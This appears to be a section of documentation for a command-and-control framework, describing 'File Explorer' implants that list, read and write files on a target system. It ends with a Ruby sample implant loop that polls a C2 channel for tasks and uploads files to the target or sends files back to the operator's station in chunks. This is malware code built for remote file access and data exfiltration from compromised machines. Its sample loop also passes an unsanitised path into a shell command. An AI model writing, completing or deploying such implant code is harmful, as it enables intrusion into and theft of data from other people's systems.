## File Explorers
File explorer implants allow us to perform 3 core functions:

- List files on the target system
- Write files to the target system
- Read files from the target system

File Explorer Implants get their instructions through the same Channel API as C2 Implants. However, File Exlorer implants only have 5 consistent Modules:

- wd - Get current working direcory
- cd - Change working directory
- ls - List folder contents
- up - Upload file to the target
- dl - Download file from the target

Because we may need to transfer large files, data infil/exfil may take multiple calls to our Station. We also want to ensure that we can transfer the data quickly. So, while a File Explorer implant may have a sleep statement to wait an interval for new instructions, we should not slow down the loops responsible for data transfer.

Sample File Explorer Implant Execution Loop:
```ruby
require 'base64'

$pwd = `pwd`

@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = verb = task.split(':')[0]
    verb = task.split(':')[1]
    if(verb == 'wd') then
      @channel.task_io(task_id, $pwd)
    elsif(verb == 'cd') then
      path = task.split(':')[2]
      $pwd = path
      @channel.task_io(task_id, $pwd)
    elsif(verb == 'ls') then
	  output = `ls #{$pwd}`.strip!
	  @channel.task_io(task_id, output)
	elsif(verb == 'up') then
      path = task.split(':')[2]
      new_file = File.open(path,'w')
      loop do
        chunk = @channel.task_io(task_id,'')
        if chunk == '' then
          break
        end
        new_file.puts(chunk)
      end
      new_file.close()
	elsif(verb == 'dl') then
	  path = task.split(':')[2]
	  File.open(path).each(nil, 1024) do |chunk|
	    @channel.task_io(task_id, chunk)
	  end
    end
  end
  sleep @interval
end
```

